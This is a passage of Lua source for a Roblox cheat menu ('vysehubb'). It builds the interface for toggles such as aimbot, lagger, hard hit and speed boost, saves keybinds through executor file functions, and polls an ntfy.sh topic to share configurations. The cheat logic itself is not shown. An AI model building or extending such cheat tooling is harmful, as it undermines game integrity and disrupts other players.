		Image = "", ScaleType = Enum.ScaleType.Crop, ZIndex = 8,
	}, avatarHolder)
	addCorner(avatar, 10)
	local displayNameLbl = create("TextLabel", {
		Name = "DisplayName", Position = UDim2.fromOffset(50, 6), Size = UDim2.new(1, -60, 0, 18),
		BackgroundTransparency = 1, Text = "", TextSize = 14, Font = Enum.Font.FredokaOne,
		TextColor3 = Color3.fromRGB(255, 255, 255), TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 7,
	}, profileBar)
	local usernameLbl = create("TextLabel", {
		Name = "Username", Position = UDim2.fromOffset(50, 24), Size = UDim2.new(1, -60, 0, 16),
		BackgroundTransparency = 1, Text = "", TextSize = 12, Font = Enum.Font.FredokaOne,
		TextColor3 = Color3.fromRGB(200, 200, 210), TextXAlignment = Enum.TextXAlignment.Left,
		TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 7,
	}, profileBar)
	task.spawn(function()
		local lp = Player or game:GetService("Players").LocalPlayer
		if not lp then return end
		displayNameLbl.Text = tostring(lp.DisplayName or lp.Name or "")
		usernameLbl.Text = "@" .. tostring(lp.Name or "")
		pcall(function()
			avatar.Image = game:GetService("Players"):GetUserThumbnailAsync(lp.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size100x100)
		end)
	end)
	local content = create("ScrollingFrame", {
		Name = "SingleScrollContent",
		Position = UDim2.fromOffset(12, 0),
		Size = UDim2.new(1, -24, 1, -6),
		BackgroundTransparency = 1, BorderSizePixel = 0, Active = true,
		ScrollingEnabled = true, ScrollingDirection = Enum.ScrollingDirection.Y,
		CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.Y,
		ScrollBarThickness = 4, ScrollBarImageColor3 = Color3.fromRGB(220, 220, 228),
		ElasticBehavior = Enum.ElasticBehavior.Never,
	}, body)
	create("UIListLayout", { Padding = UDim.new(0, 5), SortOrder = Enum.SortOrder.LayoutOrder }, content)
	create("UIPadding", { PaddingBottom = UDim.new(0, 8), PaddingRight = UDim.new(0, 4) }, content)
	local function createTab(name, order)
		local group = create("Frame", {
			Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1, Visible = true,
		}, content)
		local page = create("Frame", {
			Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1, BorderSizePixel = 0, Active = false,
			ClipsDescendants = false,
		}, group)
		create("UIListLayout", { Padding = UDim.new(0, 5), SortOrder = Enum.SortOrder.LayoutOrder }, page)
		create("UIPadding", { PaddingRight = UDim.new(0, 4), PaddingBottom = UDim.new(0, 4) }, page)
		Vest.tabs[name] = { group = group, page = page }
		return page
	end
	local function selectTab(name, instant)
		if Vest.currentTab == name and not instant then return end
		Vest.currentTab = name

		-- strong pill animation
		if Vest.tabButtons then
			for tName, btn in pairs(Vest.tabButtons) do
				Vest.styleTabButton(btn, tName == name, not instant)
			end
		end

		-- strong page transition: scale + slight slide
		for tName, data in pairs(Vest.tabs) do
			local group = data.group
			if not group then
				-- skip
			elseif tName == name then
				group.Visible = true
				local scale = group:FindFirstChild("PageScale")
				if not scale then
					scale = Instance.new("UIScale")
					scale.Name = "PageScale"
					scale.Parent = group
				end
				if instant then
					scale.Scale = 1
					group.Position = UDim2.new(0, 0, 0, 0)
				else
					scale.Scale = 0.86
					group.Position = UDim2.new(0, 0, 0, 18)
					tween(scale, { Scale = 1 }, TAB_IN)
					tween(group, { Position = UDim2.new(0, 0, 0, 0) }, TAB_IN)
				end
			else
				if group.Visible then
					if instant then
						group.Visible = false
					else
						local scale = group:FindFirstChild("PageScale")
						if not scale then
							scale = Instance.new("UIScale")
							scale.Name = "PageScale"
							scale.Parent = group
						end
						tween(scale, { Scale = 0.88 }, TAB_OUT)
						tween(group, { Position = UDim2.new(0, 0, 0, -12) }, TAB_OUT)
						task.delay(0.2, function()
							if Vest.currentTab ~= tName then
								group.Visible = false
								scale.Scale = 1
								group.Position = UDim2.new(0, 0, 0, 0)
							end
						end)
					end
				else
					group.Visible = false
				end
			end
		end

		if Vest.searchBox and not instant then
			Vest.searchBox.Text = ""
		end
	end
	Vest.selectTab = selectTab

	local function addTitle(page, text)
		create("TextLabel", {
			Size = UDim2.new(1, 0, 0, 26), BackgroundTransparency = 1,
			Text = text, TextSize = 14, Font = Enum.Font.FredokaOne,
			TextColor3 = Color3.fromRGB(255, 255, 255), TextXAlignment = Enum.TextXAlignment.Left,
		}, page)
	end
	local function addSection(page, text)
		local holder = create("Frame", { Size = UDim2.new(1, 0, 0, 30), BackgroundTransparency = 1 }, page)
		-- white accent bar
		local bar = create("Frame", {
			Position = UDim2.fromOffset(0, 7), Size = UDim2.fromOffset(3, 14),
			BackgroundColor3 = Color3.fromRGB(255, 255, 255), BorderSizePixel = 0,
		}, holder)
		addCorner(bar, 2)
		create("TextLabel", {
			Position = UDim2.fromOffset(12, 0), Size = UDim2.new(1, -16, 1, 0),
			BackgroundTransparency = 1, Text = string.upper(text),
			TextSize = _isMob and 12 or 13, Font = Enum.Font.GothamBold,
			TextColor3 = Color3.fromRGB(255, 255, 255), TextXAlignment = Enum.TextXAlignment.Left,
		}, holder)
	end
	local function addRow(page, text)
		local rowH = _isMob and 50 or 54
		local row = create("Frame", {
			Size = UDim2.new(1, 0, 0, rowH), BackgroundColor3 = Color3.fromRGB(16, 16, 20),
			BackgroundTransparency = 0.08, BorderSizePixel = 0,
		}, page)
		addCorner(row, _isMob and 14 or 16)
		-- soft outline, hover brightens
		local rowStroke = addStroke(row, Color3.fromRGB(255, 255, 255), 1.1, 0.78)
		table.insert(Vest.rows, { row = row, stroke = rowStroke })
		if not row:GetAttribute("VyseHoverBound") then
			row:SetAttribute("VyseHoverBound", true)
			row.MouseEnter:Connect(function()
				tween(row, { BackgroundTransparency = 0.04 }, MEDIUM)
				tween(rowStroke, { Transparency = 0.35 }, MEDIUM)
			end)
			row.MouseLeave:Connect(function()
				tween(row, { BackgroundTransparency = 0.12 }, MEDIUM)
				tween(rowStroke, { Transparency = 0.72 }, MEDIUM)
			end)
		end
		-- soft silver gradient on cards
		create("UIGradient", {
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, Color3.fromRGB(28, 28, 34)),
				ColorSequenceKeypoint.new(1, Color3.fromRGB(14, 14, 18)),
			}),
			Rotation = 90,
		}, row)
		create("TextLabel", {
			Position = UDim2.fromOffset(16, 0), Size = UDim2.new(1, -150, 1, 0),
			BackgroundTransparency = 1, Text = text, TextSize = 15,
			Font = Enum.Font.GothamBold, TextColor3 = Color3.fromRGB(245, 245, 250),
			TextXAlignment = Enum.TextXAlignment.Left, TextTruncate = Enum.TextTruncate.AtEnd,
			ZIndex = 2,
		}, row)
		local container = create("Frame", {
			AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -10, 0.5, 0),
			Size = UDim2.new(0, 0, 1, 0), AutomaticSize = Enum.AutomaticSize.X,
			BackgroundTransparency = 1,
		}, row)
		create("UIListLayout", {
			FillDirection = Enum.FillDirection.Horizontal,
			HorizontalAlignment = Enum.HorizontalAlignment.Right,
			VerticalAlignment = Enum.VerticalAlignment.Center,
			Padding = UDim.new(0, 8), SortOrder = Enum.SortOrder.LayoutOrder,
		}, container)
		return row, container
	end
	local BINDS_FILE = "VestHubKeybinds.json"
	local savedBinds = {}
	pcall(function()
		if type(isfile) == "function" and isfile(BINDS_FILE) then
			local data = game:GetService("HttpService"):JSONDecode(readfile(BINDS_FILE))
			if type(data) == "table" then savedBinds = data end
		end
	end)
	function Vest.saveBinds()
		pcall(function()
			local data = {}
			for _, bind in ipairs(Vest.binds) do
				if bind.id then data[bind.id] = bind.key and bind.key.Name or "" end
			end
			writefile(BINDS_FILE, game:GetService("HttpService"):JSONEncode(data))
		end)
	end
	local function keyLabel(keyCode)
		if not keyCode then return "-" end
		local name = keyCode.Name:gsub("^Keypad", "Num"):gsub("^Right", "R"):gsub("^Left", "L")
		return name
	end
	local function createKeybind(container, defaultKey, callback, id)
		local bind = { key = defaultKey, default = defaultKey, callback = callback, id = id, boxes = {} }
		if id and savedBinds[id] ~= nil then
			if savedBinds[id] == "" then
				bind.key = nil
			else
				local okKey, keyCode = pcall(function() return Enum.KeyCode[savedBinds[id]] end)
				if okKey and keyCode then bind.key = keyCode end
			end
		end
		function bind.refresh()
			for _, box in ipairs(bind.boxes) do box.Text = keyLabel(bind.key) end
		end
		function bind.attach(target)
			local box = create("TextButton", {
				Size = UDim2.fromOffset(34, 26), AutomaticSize = Enum.AutomaticSize.X,
				LayoutOrder = 1, BackgroundColor3 = THEME.field, AutoButtonColor = false,
				Text = keyLabel(bind.key), TextSize = 12,
				Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
			}, target)
			addCorner(box, 8); addGloss(box, 8, 0.8); addPress(box)
			local boxStroke = addStroke(box, THEME.stroke, 1, 0.4)
			create("UIPadding", { PaddingLeft = UDim.new(0, 9), PaddingRight = UDim.new(0, 9) }, box)
			box.MouseButton1Click:Connect(function()
				if Vest.listening then return end
				Vest.listening = true; box.Text = "..."
				tween(boxStroke, { Color = THEME.accent, Transparency = 0 })
				local connection
				connection = userInputService.InputBegan:Connect(function(input)
					if not isBindableInput(input) then return end
					connection:Disconnect()
					bind.key = input.KeyCode ~= Enum.KeyCode.Escape and input.KeyCode or nil
					if bind.key then
						for _, other in ipairs(Vest.binds) do
							if other ~= bind and other.key == bind.key then other.key = nil; other.refresh() end
						end
					end
					bind.refresh()
					Vest.saveBinds()
					tween(boxStroke, { Color = THEME.stroke, Transparency = 0.4 })
					task.defer(function() Vest.listening = false end)
				end)
			end)
			table.insert(bind.boxes, box)
			return box
		end
		bind.attach(container)
		table.insert(Vest.binds, bind)
		return bind
	end
	local function addInput(page, text, key, default, callback)
		local _, container = addRow(page, text)
		Vest.config[key] = default
		local step = (key and (string.find(string.lower(tostring(key)), "speed") or string.find(string.lower(tostring(key)), "lagger"))) and 0.5 or 1
		local function apply(newVal)
			newVal = tonumber(newVal)
			if not newVal then return end
			newVal = math.max(0, newVal)
			if step < 1 then
				newVal = math.floor(newVal * 10 + 0.5) / 10
			else
				newVal = math.floor(newVal + 0.5)
			end
			Vest.config[key] = newVal
			if valueLabel then valueLabel.Text = tostring(newVal) end
			if callback then callback(newVal) end
		end
		local minusBtn = create("TextButton", {
			Size = UDim2.fromOffset(34, 30), LayoutOrder = 1,
			BackgroundColor3 = Color3.fromRGB(28, 32, 42), AutoButtonColor = false,
			Text = "−", TextSize = 16, Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
		}, container)
		addCorner(minusBtn, 8)
		addStroke(minusBtn, THEME.stroke, 1, 0.5)
		addPress(minusBtn)
		local valueFrame = create("Frame", {
			Size = UDim2.fromOffset(60, 30), LayoutOrder = 2,
			BackgroundColor3 = Color3.fromRGB(22, 26, 36), BorderSizePixel = 0,
		}, container)
		addCorner(valueFrame, 8)
		addStroke(valueFrame, THEME.stroke, 1, 0.45)
		local valueLabel = create("TextLabel", {
			Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1,
			Text = tostring(default), TextSize = 13, Font = Enum.Font.FredokaOne,
			TextColor3 = Color3.fromRGB(255, 255, 255),
		}, valueFrame)
		local plusBtn = create("TextButton", {
			Size = UDim2.fromOffset(34, 30), LayoutOrder = 3,
			BackgroundColor3 = Color3.fromRGB(28, 32, 42), AutoButtonColor = false,
			Text = "+", TextSize = 16, Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
		}, container)
		addCorner(plusBtn, 8)
		addStroke(plusBtn, THEME.stroke, 1, 0.5)
		addPress(plusBtn)
		local function bindStep(btn, dir)
			local holding = false
			local function stepOnce()
				apply((tonumber(Vest.config[key]) or default) + dir * step)
			end
			btn.Activated:Connect(function()
				if holding then return end
				stepOnce()
			end)
			btn.MouseButton1Down:Connect(function()
				holding = true
				stepOnce()
				task.spawn(function()
					task.wait(0.35)
					while holding and btn.Parent do
						stepOnce()
						task.wait(0.07)
					end
				end)
			end)
			btn.MouseButton1Up:Connect(function() holding = false end)
			btn.MouseLeave:Connect(function() holding = false end)
		end
		bindStep(minusBtn, -1)
		bindStep(plusBtn, 1)
		local box = create("TextBox", {
			Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1,
			Text = "", TextTransparency = 1, ClearTextOnFocus = true,
			TextSize = 13, Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
		}, valueFrame)
		box.Focused:Connect(function()
			box.Text = tostring(Vest.config[key] or default)
			box.TextTransparency = 0
			valueLabel.Visible = false
		end)
		box.FocusLost:Connect(function()
			box.TextTransparency = 1
			valueLabel.Visible = true
			local v = tonumber(box.Text)
			if v then apply(v) else valueLabel.Text = tostring(Vest.config[key] or default) end
		end)
	end
	local function createSwitch(container, default, onChanged)
		local state = default
		local trackButton = create("TextButton", {
			Size = UDim2.fromOffset(50, 24), LayoutOrder = 2,
			BackgroundColor3 = THEME.switchOff, AutoButtonColor = false, Text = "",
		}, container)
			addCorner(trackButton, 14); addPress(trackButton)
			create("UIGradient", {
				Color = ColorSequence.new(Color3.new(1, 1, 1), Color3.fromRGB(150, 150, 160)), Rotation = 90,
			}, trackButton)
			addGloss(trackButton, 13, 0.38)
			local glowStroke = addStroke(trackButton, THEME.accent, 1.8, 1)
		local knob = create("Frame", {
			Size = UDim2.fromOffset(20, 20), AnchorPoint = Vector2.new(0, 0.5),
			Position = UDim2.new(0, 2, 0.5, 0), BackgroundColor3 = Color3.new(1, 1, 1), BorderSizePixel = 0,
		}, trackButton)
		addCorner(knob, 10)
		addStroke(knob, Color3.new(0, 0, 0), 1, 0.8)
		create("UIGradient", {
			Color = ColorSequence.new(Color3.new(1, 1, 1), Color3.fromRGB(185, 185, 200)), Rotation = 90,
		}, knob)
		local knobScale = create("UIScale", { Scale = 1 }, knob)
		local function render(animate)
			-- enabled: white track + dark knob; disabled: dark track + light knob
			local onColor = (THEME.switchOn or Color3.fromRGB(255, 255, 255))
			local trackGoal = { BackgroundColor3 = state and onColor or THEME.switchOff }
			local glowGoal  = { Color = Color3.fromRGB(255, 255, 255), Transparency = state and 0.45 or 0.75 }
			local knobGoal  = {
				Position = state and UDim2.new(1, -22, 0.5, 0) or UDim2.new(0, 2, 0.5, 0),
				BackgroundColor3 = state and Color3.fromRGB(20, 20, 24) or Color3.fromRGB(210, 210, 220),
			}
			if not animate then
				for p, v in pairs(trackGoal) do trackButton[p] = v end
				for p, v in pairs(glowGoal)  do glowStroke[p]  = v end
				knob.Position = knobGoal.Position
				knob.BackgroundColor3 = knobGoal.BackgroundColor3
				return
			end
			tween(trackButton, trackGoal, MEDIUM)
			tween(glowStroke,  glowGoal,  MEDIUM)
			tween(knob, knobGoal, MEDIUM)
			knobScale.Scale = 1.15; tween(knobScale, { Scale = 1 }, MEDIUM)
		end
		local function setState(value, silent)
			state = value
			render(true)
			if not silent then onChanged(state) end
		end
		trackButton.MouseButton1Click:Connect(function() setState(not state) end)
		table.insert(Vest.accentListeners, function() render(true) end)
			table.insert(Vest.modeListeners, function()
				tween(glowStroke, { Transparency = state and 0.22 or 0.62 }, MEDIUM)
		end)
		render(false)
		local function setTo(value, silent) if state ~= value then setState(value, silent) end end
		return function() setState(not state) end, function() return state end, setTo
	end
	Vest.toggles = {}
	Vest.toggleList = {}
	Vest.liveFeatures = {
		aimbot = "Aimbot", tpBat = "TP Bat", antiBat = "Anti Bat", antiLagger = "Anti Lagger",
		hardHit = "Hard Hit", perfectHit = "Perfect Hit", carrySpeed = "Carry Speed",
		lagger = "Lagger", speedBoost = "Speed Boost", autoplay = "Autoplay", autoCarry = "Auto Carry Speed",
	}
	local function addToggle(page, text, key, default, bindKey, callback)
		local _, container = addRow(page, text)
		Vest.config[key] = default
		local flip, getState, setTo = createSwitch(container, default, function(state)
			Vest.config[key] = state
			-- toggle toasts removed; visual switch state is enough feedback
			if callback then callback(state) end
		end)
		local entry = { text = text, key = key, flip = flip, get = getState, set = setTo }
		if bindKey then entry.bind = createKeybind(container, bindKey, flip, "toggle:" .. key) end
		Vest.toggles[key] = entry
		table.insert(Vest.toggleList, entry)
		local feature = Vest.liveFeatures[key]
		if feature then
			local function sync(value)
				Vest.config[key] = value == true
				setTo(Vest.config[key], true)
			end
			toggleStateSetters[feature] = sync
			toggleVisualUpdaters[feature] = function() sync(toggleStates[feature]) end
		end
		return entry
	end
	local function addBind(page, text, defaultKey, callback)
		local _, container = addRow(page, text)
		createKeybind(container, defaultKey, callback, "bind:" .. text)
	end
	local function addButton(page, text, buttonText, callback)
		local _, container = addRow(page, text)
		local button = create("TextButton", {
			Size = UDim2.fromOffset(72, 28), LayoutOrder = 2,
			BackgroundColor3 = THEME.field, AutoButtonColor = false,
			Text = buttonText, TextSize = 11, Font = Enum.Font.FredokaOne,
			TextColor3 = Color3.fromRGB(255, 255, 255),
		}, container)
		addCorner(button, 8); addGloss(button, 8, 0.78)
		addStroke(button, THEME.stroke, 1, 0.4); addPress(button)
		button.MouseButton1Click:Connect(callback)
	end
	local function addSlider(page, text, key, minimum, maximum, default, callback)
		local _, container = addRow(page, text)
		Vest.config[key] = default
		local valueLabel = create("TextLabel", {
			Size = UDim2.fromOffset(34, 26), LayoutOrder = 2, BackgroundTransparency = 1,
			Text = tostring(default), TextSize = 13, Font = Enum.Font.FredokaOne, TextColor3 = Color3.fromRGB(255, 255, 255),
		}, container)
		local hitbox = create("TextButton", {
			Size = UDim2.fromOffset(142, 34), LayoutOrder = 1, BackgroundTransparency = 1,
			AutoButtonColor = false, Text = "", Active = true,
		}, container)
		local rail = create("Frame", {
			Size = UDim2.new(1, -14, 0, 6), Position = UDim2.new(0, 7, 0.5, -3),
			BackgroundColor3 = THEME.switchOff, BorderSizePixel = 0,
		}, hitbox)
		addCorner(rail, 3)
		local fill = create("Frame", {
			Size = UDim2.fromScale((default - minimum) / (maximum - minimum), 1),
			BackgroundColor3 = THEME.accent, BorderSizePixel = 0,
		}, rail)
		addCorner(fill, 3)
		create("UIGradient", {
			Color = ColorSequence.new(Color3.new(1, 1, 1), Color3.fromRGB(165, 165, 175)), Rotation = 90,
		}, fill)
		local dot = create("Frame", {
			Size = UDim2.fromOffset(13, 13), AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(1, 0.5), BackgroundColor3 = Color3.new(1, 1, 1), BorderSizePixel = 0,
		}, fill)
		addCorner(dot, 7); addStroke(dot, Color3.new(0, 0, 0), 1, 0.75)
		local dotScale = create("UIScale", { Scale = 1 }, dot)
		table.insert(Vest.accentListeners, function() tween(fill, { BackgroundColor3 = THEME.accent }) end)
		local sliding
		local function setValue(value, silent)
			value = math.clamp(math.floor(value + 0.5), minimum, maximum)
			if Vest.config[key] == value then return end
			Vest.config[key] = value
			valueLabel.Text = tostring(value)
			local alpha = (value - minimum) / (maximum - minimum)
			tween(fill, { Size = UDim2.fromScale(alpha, 1) }, TweenInfo.new(0.06))
			if not silent and callback then callback(value) end
		end
		local function update(x)
			local width = rail.AbsoluteSize.X
			if width <= 0 then return end
			local alpha = math.clamp((x - rail.AbsolutePosition.X) / width, 0, 1)
			setValue(minimum + (maximum - minimum) * alpha)
		end
		hitbox.InputBegan:Connect(function(input)
			if not sliding and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
				sliding = input
				tween(dotScale, { Scale = 1.3 }, POP)
				update(input.Position.X)
			end
		end)
		track(userInputService.InputChanged:Connect(function(input)
			if sliding and (input == sliding or (sliding.UserInputType == Enum.UserInputType.MouseButton1 and input.UserInputType == Enum.UserInputType.MouseMovement)) then
				update(input.Position.X)
			end
		end))
		track(userInputService.InputEnded:Connect(function(input)
			if sliding and (input == sliding or (sliding.UserInputType == Enum.UserInputType.MouseButton1 and input.UserInputType == Enum.UserInputType.MouseButton1)) then
				sliding = nil
				tween(dotScale, { Scale = 1 }, POP)
			end
		end))
		return function(value) setValue(value, true) end
	end
	local function updateBlurPart()
		local currentCamera = workspace.CurrentCamera
		if blurPart.Parent ~= currentCamera then blurPart.Parent = currentCamera end
		if not main.Visible then return end
		local position = main.AbsolutePosition + Vector2.new(BLUR_INSET, BLUR_INSET)
		local size     = main.AbsoluteSize - Vector2.new(BLUR_INSET * 2, BLUR_INSET * 2)
		if size.X <= 0 or size.Y <= 0 then return end
		local cameraFrame = currentCamera.CFrame
		local function toWorld(x, y)
			local ray = currentCamera:ViewportPointToRay(x, y)
			return ray.Origin + ray.Direction * (BLUR_DEPTH / ray.Direction:Dot(cameraFrame.LookVector))
		end
		local topLeft     = toWorld(position.X, position.Y)
		local bottomRight = toWorld(position.X + size.X, position.Y + size.Y)
		local relative    = cameraFrame:VectorToObjectSpace(bottomRight - topLeft)
		blurPart.Size  = Vector3.new(math.abs(relative.X), math.abs(relative.Y), 0.01)
		blurPart.CFrame = CFrame.new((topLeft + bottomRight) / 2) * (cameraFrame - cameraFrame.Position)
	end
	track(runService.RenderStepped:Connect(updateBlurPart))
	local function applyBlur(enabled)
		Vest.blurActive = enabled
		if enabled then dof.Enabled = true end
		tween(blurPart, { Transparency = enabled and BLUR_TRANSPARENCY or 1 }, MEDIUM)
		if not enabled then
			task.delay(0.35, function() if not Vest.blurActive then dof.Enabled = false end end)
		end
	end
	local function refreshBlur()
		applyBlur(false) -- keep the copied GUI sharp; no backdrop blur
	end
	-- Shared slide state for minimize + toggle button + Toggle UI
	Vest._slideOrig = Vest._slideOrig or nil
	Vest._sliding = false
	local function ensureReopenChip()
		if Vest._reopenBtn and Vest._reopenBtn.Parent then return end
		pcall(function()
			local rb = create("TextButton", {
				Name = "VyseReopen",
				Size = UDim2.fromOffset(36, 72),
				Position = UDim2.new(0, 6, 0.5, -36),
				BackgroundColor3 = Color3.fromRGB(16, 16, 20),
				Text = "›",
				TextSize = 22,
				Font = Enum.Font.GothamBold,
				TextColor3 = Color3.fromRGB(255, 255, 255),
				AutoButtonColor = false,
				ZIndex = 50,
			}, vestScreenGui)
			addCorner(rb, 10)
			addStroke(rb, Color3.fromRGB(80, 80, 90), 1, 0.3)
			Vest._reopenBtn = rb
			rb.MouseButton1Click:Connect(function()
				local opener = _G.__VYSEHUBSetVisible
				if type(opener) == "function" then opener(true)
				elseif type(_G.__VYSEHUBToggleUI) == "function" then _G.__VYSEHUBToggleUI()
				end
			end)
		end)
	end
	local function setVisible(visible)
		visible = visible == true
		if Vest._sliding then return end
		Vest.visible = visible
		if visible then
			-- open: slide back in from side
			if Vest._reopenBtn then pcall(function() Vest._reopenBtn:Destroy() end); Vest._reopenBtn = nil end
			main.Visible = true
			local target = Vest._slideOrig
			if not target then
				if _G.__ExoticRealMobile or _G.__VestMobileMode then
					main.AnchorPoint = Vector2.new(0.5, 0.5)
					target = UDim2.fromScale(0.5, 0.5)
				else
					target = main.Position
				end
			end
			local w = math.max(main.AbsoluteSize.X, main.Size.X.Offset, 320)
			-- start off-screen left then slide in
			main.Position = UDim2.new(0, -w - 40, target.Y.Scale, target.Y.Offset)
			main.BackgroundTransparency = Vest.clearMode and GLASS_TRANSPARENCY or BLAND.transparency
			mainScale.Scale = fitScale()
			Vest._sliding = true
			tween(main, { Position = target }, TweenInfo.new(0.32, Enum.EasingStyle.Quart, Enum.EasingDirection.Out))
			tween(mainScale, { Scale = fitScale() }, POP)
			task.delay(0.34, function()
				Vest._sliding = false
				Vest._slideOrig = nil
			end)
			refreshBlur()
			return
		end
		-- close: slide to the side (left)
		Vest._sliding = true
		Vest._slideOrig = main.Position
		local w = math.max(main.AbsoluteSize.X, main.Size.X.Offset, 320)
		local slideTo = UDim2.new(0, -w - 40, main.Position.Y.Scale, main.Position.Y.Offset)
		tween(main, { Position = slideTo }, TweenInfo.new(0.32, Enum.EasingStyle.Quart, Enum.EasingDirection.In))
		tween(main, { BackgroundTransparency = 1 }, MEDIUM)
		applyBlur(false)
		task.delay(0.34, function()
			if not Vest.visible then
				main.Visible = false
				ensureReopenChip()
			end
			Vest._sliding = false
		end)
	end
	-- ONE open button: rounded pill, text exactly "vysehubb"
	local vToggleButton = create("TextButton", {
		Name = "VYSEHUBToggle",
		AnchorPoint = Vector2.new(0, 0.5),
		Position = UDim2.new(0, 14, 0.5, 0),
		Size = UDim2.fromOffset(132, 40),
		BackgroundColor3 = Color3.fromRGB(16, 16, 20),
		BackgroundTransparency = 0.05,
		AutoButtonColor = false,
		Text = "vysehubb",
		TextSize = 15,
		Font = Enum.Font.GothamBold,
		TextColor3 = Color3.fromRGB(255, 255, 255),
		ZIndex = 10000,
		Active = true,
		Selectable = true,
	}, vestScreenGui)
	addCorner(vToggleButton, 20)
	local openStroke = addStroke(vToggleButton, Color3.fromRGB(255, 255, 255), 1.2, 0.45)
	create("UIGradient", {
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(32, 32, 38)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(12, 12, 16)),
		}),
		Rotation = 90,
	}, vToggleButton)
	local openScale = create("UIScale", { Scale = 1 }, vToggleButton)
	local _toggleBusy = false
	local function toggleMainUi()
		if _toggleBusy then return end
		_toggleBusy = true
		task.delay(0.15, function() _toggleBusy = false end)
		pcall(function()
			tween(openScale, { Scale = 0.94 }, TweenInfo.new(0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out))
			task.delay(0.08, function()
				if openScale and openScale.Parent then
					tween(openScale, { Scale = 1 }, TweenInfo.new(0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.Out))
				end
			end)
		end)
		setVisible(not Vest.visible)
	end
	-- single activation path (mouse/touch/gamepad); avoid double-fire
	vToggleButton.Activated:Connect(toggleMainUi)
	vToggleButton.MouseEnter:Connect(function()
		pcall(function()
			tween(openStroke, { Transparency = 0.15 }, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out))
			tween(vToggleButton, { BackgroundTransparency = 0 }, TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out))
		end)
	end)
	vToggleButton.MouseLeave:Connect(function()
		pcall(function()
			tween(openStroke, { Transparency = 0.45 }, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out))
			tween(vToggleButton, { BackgroundTransparency = 0.05 }, TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out))
		end)
	end)
	_G.__VYSEHUBToggleUI = toggleMainUi
	_G.__VYSEHUBSetVisible = setVisible
	local unloadAllFeatures
	function Vest.unload()
		if Vest.unloading then return end
		Vest.unloading = true
		if unloadAllFeatures then pcall(unloadAllFeatures) end
		for _, c in ipairs(Vest.connections) do pcall(function() c:Disconnect() end) end
		table.clear(Vest.connections)
		setVisible(false)
		task.delay(0.3, function()
			pcall(function() vestScreenGui:Destroy() end)
			pcall(function() blurPart:Destroy() end)
			pcall(function() dof:Destroy() end)
		end)
	end
	local function applyClearMode(enabled)
		Vest.clearMode = enabled
		for _, gloss in ipairs(Vest.glassFrames) do gloss.Visible = enabled end
		for _, shade in ipairs(Vest.shades) do shade.Enabled = enabled end
		rimGradient.Enabled = enabled
		rimStroke.Color = enabled and Color3.new(1, 1, 1) or BLAND.stroke
		rimStroke.Transparency = enabled and 0.15 or 0.3
		main.BackgroundColor3 = enabled and Color3.new(1, 1, 1) or BLAND.background
		if Vest.visible then
			tween(main, { BackgroundTransparency = enabled and GLASS_TRANSPARENCY or BLAND.transparency }, MEDIUM)
		end
		for _, entry in ipairs(Vest.rows) do
			tween(entry.row, { BackgroundColor3 = enabled and THEME.row or BLAND.row,
				BackgroundTransparency = enabled and 0.35 or BLAND.rowTransparency }, MEDIUM)
			tween(entry.stroke, { Color = enabled and THEME.stroke or BLAND.stroke }, MEDIUM)
		end
		for _, listener in ipairs(Vest.modeListeners) do listener() end
		refreshBlur()
	end
	local function feat(name, state)
		if not toggleStates then return end
		toggleStates[name] = state
		pcall(function()
			if toggleStateSetters and toggleStateSetters[name] then
				toggleStateSetters[name](state)
			end
		end)
		pcall(function()
			if FeaturePostToggle and FeaturePostToggle[name] then
				FeaturePostToggle[name](state)
			end
		end)
		pcall(function()
			if toggleVisualUpdaters and toggleVisualUpdaters[name] then
				toggleVisualUpdaters[name]()
			end
		end)
		pcall(saveConfig)
	end
	local function ts(name)
		return (toggleStates and toggleStates[name] == true) or false
	end
	unloadAllFeatures = function()
		if _G.__ExoticSaveConfigNow then pcall(_G.__ExoticSaveConfigNow) end
		_L.unloading = true
		for name, state in pairs(toggleStates or {}) do
			if type(state) == "boolean" then
				toggleStates[name] = false
				local setter = toggleStateSetters and toggleStateSetters[name]
				if type(setter) == "function" then pcall(setter, false) end
				local postToggle = FeaturePostToggle and FeaturePostToggle[name]
				if type(postToggle) == "function" then pcall(postToggle, false) end
			end
		end
		pcall(saveConfig)
		local runtime = _G.__EXOTIC_STATE
		if type(runtime) == "table" then
			runtime.alive = false
			for _, stopper in ipairs(runtime.stoppers or {}) do pcall(stopper) end
			for _, connection in ipairs(runtime.conns or {}) do
				pcall(function() connection:Disconnect() end)
			end
			table.clear(runtime.stoppers or {})
			table.clear(runtime.conns or {})
		end
		_G.__EXOTIC_STATE = nil
		_G.__ExoticTrackConn = nil
		_G.__ExoticTrackStopper = nil
	end
local VEST_SHARE_BASE, VEST_SHARE_PREFIX, VEST_SHARE_CHUNK = "https://ntfy.sh/", "vyse-cfg-", 3000
local function vestMessages(topic)
local ok, body = pcall(function() return game:HttpGet(VEST_SHARE_BASE..topic.."/json?poll=1&since=all") end)
if not ok or type(body) ~= "string" then return nil end
local out = {}
